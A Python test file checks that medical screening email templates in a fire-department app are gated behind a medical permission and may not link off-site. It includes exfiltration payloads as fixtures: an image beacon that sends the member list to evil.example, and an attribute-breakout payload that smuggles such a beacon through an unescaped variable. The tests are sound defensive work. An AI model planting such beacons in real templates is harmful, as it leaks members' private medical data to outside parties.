"""The medical screening email templates cannot be rewritten to leak what they carry.

They name a member's screening, and the medical clearance digest lists every
member in a gated seat who will not be cleared. ``settings.manage`` reaches
the template editor without ``medical_screening.view``, so a settings editor
could save ``<img src="https://elsewhere/?d={{members_text}}">`` and collect
the list from every recipient who opens the email. Owner decision
(2026-12-15), both halves:

* editing one of these templates, or its attachments, needs
  ``medical_screening.view``;
* its HTML may only link to the app's own host, a lone placeholder, mailto:
  or tel:, as the credential templates already may.
"""

import uuid
from types import SimpleNamespace
from unittest.mock import AsyncMock, patch

import pytest
from fastapi import HTTPException

from app.api.v1.endpoints import email_templates as ep
from app.models.email_template import EmailTemplate, EmailTemplateType
from app.models.user import Organization, User
from app.schemas.email_template import EmailTemplateUpdate
from app.services import email_template_service as svc_module
from app.services.email_template_service import (
    ALWAYS_SENT_TYPES,
    RECIPIENT_ONLY_TYPES,
    EmailTemplateService,
    TemplateFieldsRefusedError,
    is_medical_template,
    protected_template_link_problems,
)

_BEACON = '<p>List</p><img src="https://evil.example/d?m={{members_text}}">'
# Passes a check of the URL attributes as written: the <img> sits inside a
# title. The raw {{members_html}} carries quotes, so once rendered it closes
# the title early and the <img> becomes markup, its src running on into the
# escaped member list.
BREAKOUT = (
    '<p title="{{members_html}}<img src=\'https://evil.example/?d=">'
    "{{members_text}}'></p>"
)
_MEDICAL = sorted(RECIPIENT_ONLY_TYPES)


@pytest.fixture(autouse=True)
def _frontend_url(monkeypatch):
    monkeypatch.setattr(
        svc_module.app_settings, "FRONTEND_URL", "https://logbook.fd.example"
    )


@pytest.mark.unit
class TestWhichTemplates:
    @pytest.mark.parametrize("template_type", _MEDICAL)
    def test_every_medical_template_is_covered(self, template_type):
        assert is_medical_template(template_type)
        assert is_medical_template(template_type.value)

    def test_an_ordinary_template_is_not(self):
        assert not is_medical_template(EmailTemplateType.EVENT_REMINDER)

    @pytest.mark.parametrize("template_type", _MEDICAL)
    def test_every_shipped_default_passes_the_link_rule(self, template_type):
        default = next(
            d
            for d in EmailTemplateService._DEFAULT_TEMPLATE_DEFS
            if d["type"] == template_type
        )

        assert protected_template_link_problems(default["html"]) == []


@pytest.mark.unit
class TestRawMarkupInsideATag:
    def test_a_raw_variable_inside_an_attribute_is_refused(self):
        assert protected_template_link_problems(BREAKOUT) != []

    def test_a_raw_variable_in_text_is_allowed(self):
        assert protected_template_link_problems("<div>{{members_html}}</div>") == []

    def test_a_colour_or_class_in_an_attribute_is_allowed(self):
        html = (
            '<td style="background:{{header_accent}}" class="{{content_class}}">'
            '<span style="background:{{chip_tint}}">x</span></td>'
        )

        assert protected_template_link_problems(html) == []

    def test_an_escaped_variable_in_an_attribute_is_allowed(self):
        assert protected_template_link_problems('<p title="{{member_count}}">') == []

    @pytest.mark.parametrize(
        "template_type", sorted(ALWAYS_SENT_TYPES | RECIPIENT_ONLY_TYPES)
    )
    def test_every_protected_default_still_passes(self, template_type):
        default = next(
            d
            for d in EmailTemplateService._DEFAULT_TEMPLATE_DEFS
            if d["type"] == template_type
        )

        assert protected_template_link_problems(default["html"]) == []


async def _officer(db_session, org, permissions):
    row = User(
        organization_id=str(org.id),
        username=f"officer-{uuid.uuid4().hex[:8]}",
        email=f"officer-{uuid.uuid4().hex[:8]}@fd.example",
        first_name="Ofc",
        last_name="Icer",
    )
    db_session.add(row)
    await db_session.flush()
    return SimpleNamespace(
        id=str(row.id),
        username=row.username,
        organization_id=str(org.id),
        rank=None,
        positions=[SimpleNamespace(permissions=permissions)],
        roles=[],
    )


async def _setup(db_session, template_type, allow_attachments=False):
    org = Organization(
        name="Template FD", slug=f"tpl-{uuid.uuid4().hex[:10]}", timezone="UTC"
    )
    db_session.add(org)
    await db_session.flush()
    template = EmailTemplate(
        organization_id=str(org.id),
        template_type=template_type,
        name="Stored",
        subject="Stored subject",
        html_body="<p>Stored</p>",
        text_body="Stored",
        is_active=True,
        allow_attachments=allow_attachments,
    )
    db_session.add(template)
    await db_session.flush()
    return org, template


async def _update(db_session, template, user, payload):
    with (
        patch.object(ep, "log_audit_event", AsyncMock()),
        patch.object(ep, "ensure_stepup", AsyncMock()),
    ):
        await ep.update_email_template(
            str(template.id),
            EmailTemplateUpdate.model_validate(payload),
            SimpleNamespace(headers={}),
            access_token=None,
            db=db_session,
            current_user=user,
        )


@pytest.mark.integration
class TestWhoMayEdit:
    @pytest.mark.parametrize("template_type", _MEDICAL)
    async def test_settings_manage_alone_is_refused(self, db_session, template_type):
        org, template = await _setup(db_session, template_type)
        secretary = await _officer(db_session, org, ["settings.manage"])

        with pytest.raises(HTTPException) as exc:
            await _update(db_session, template, secretary, {"subject": "New"})

        assert exc.value.status_code == 403
        assert "medical screening" in exc.value.detail
        assert template.subject == "Stored subject"

    async def test_switching_it_off_is_an_edit_too(self, db_session):
        org, template = await _setup(
            db_session, EmailTemplateType.MEDICAL_CLEARANCE_DIGEST
        )
        secretary = await _officer(db_session, org, ["settings.manage"])

        with pytest.raises(HTTPException) as exc:
            await _update(db_session, template, secretary, {"is_active": False})

        assert exc.value.status_code == 403
        assert template.is_active is True

    async def test_a_medical_viewer_who_manages_settings_may_edit(self, db_session):
        org, template = await _setup(
            db_session, EmailTemplateType.MEDICAL_CLEARANCE_DIGEST
        )
        officer = await _officer(
            db_session, org, ["settings.manage", "medical_screening.view"]
        )

        await _update(db_session, template, officer, {"subject": "Clearance list"})

        assert template.subject == "Clearance list"

    async def test_an_ordinary_template_still_needs_only_settings(self, db_session):
        org, template = await _setup(db_session, EmailTemplateType.EVENT_REMINDER)
        secretary = await _officer(db_session, org, ["settings.manage"])

        await _update(db_session, template, secretary, {"subject": "Soon"})

        assert template.subject == "Soon"

    async def test_an_attachment_cannot_be_added_without_medical_access(
        self, db_session
    ):
        org, template = await _setup(
            db_session, EmailTemplateType.SCREENING_SCHEDULED, allow_attachments=True
        )
        secretary = await _officer(db_session, org, ["settings.manage"])

        with pytest.raises(HTTPException) as exc:
            await ep.upload_attachment(
                str(template.id),
                file=SimpleNamespace(filename="x.pdf"),
                db=db_session,
                current_user=secretary,
            )

        assert exc.value.status_code == 403

    async def test_an_attachment_cannot_be_removed_without_medical_access(
        self, db_session
    ):
        org, template = await _setup(
            db_session, EmailTemplateType.SCREENING_SCHEDULED, allow_attachments=True
        )
        secretary = await _officer(db_session, org, ["settings.manage"])

        with pytest.raises(HTTPException) as exc:
            await ep.delete_attachment(
                str(template.id),
                str(uuid.uuid4()),
                db=db_session,
                current_user=secretary,
            )

        assert exc.value.status_code == 403


@pytest.mark.integration
class TestWhatTheyMayLinkTo:
    @pytest.mark.parametrize("template_type", _MEDICAL)
    async def test_the_service_refuses_an_off_site_link(
        self, db_session, template_type
    ):
        org, template = await _setup(db_session, template_type)

        with pytest.raises(TemplateFieldsRefusedError) as refused:
            await EmailTemplateService(db_session).update_template(
                str(template.id), str(org.id), html_body=_BEACON
            )

        assert set(refused.value.fields) == {"html_body"}
        assert "evil.example" in refused.value.fields["html_body"]

    async def test_the_refusal_names_the_field_so_the_rest_can_save(self, db_session):
        # The editor resends a refused save without the flagged fields, so the
        # refusal has to name them, and name every one at once.
        org, template = await _setup(
            db_session, EmailTemplateType.MEDICAL_CLEARANCE_DIGEST
        )
        officer = await _officer(
            db_session, org, ["settings.manage", "medical_screening.view"]
        )

        with pytest.raises(HTTPException) as exc:
            await _update(
                db_session,
                template,
                officer,
                {"subject": "List: {{members_text}}", "html_body": BREAKOUT},
            )

        assert exc.value.status_code == 422
        assert {e["field"] for e in exc.value.detail} == {"subject", "html_body"}
        assert template.html_body == "<p>Stored</p>"

    async def test_even_a_medical_viewer_cannot_add_a_beacon(self, db_session):
        org, template = await _setup(
            db_session, EmailTemplateType.MEDICAL_CLEARANCE_DIGEST
        )
        officer = await _officer(
            db_session, org, ["settings.manage", "medical_screening.view"]
        )

        with pytest.raises(HTTPException) as exc:
            await _update(db_session, template, officer, {"html_body": _BEACON})

        assert exc.value.status_code == 422
        assert [e["field"] for e in exc.value.detail] == ["html_body"]
        assert template.html_body == "<p>Stored</p>"

    async def test_an_own_host_link_and_a_placeholder_are_allowed(self, db_session):
        org, template = await _setup(
            db_session, EmailTemplateType.MEDICAL_CLEARANCE_DIGEST
        )
        html = (
            '<a href="{{screening_url}}">Open</a>'
            '<a href="https://logbook.fd.example/medical-screening">Here</a>'
            "{{members_html}}"
        )

        await EmailTemplateService(db_session).update_template(
            str(template.id), str(org.id), html_body=html
        )

        assert template.html_body == html
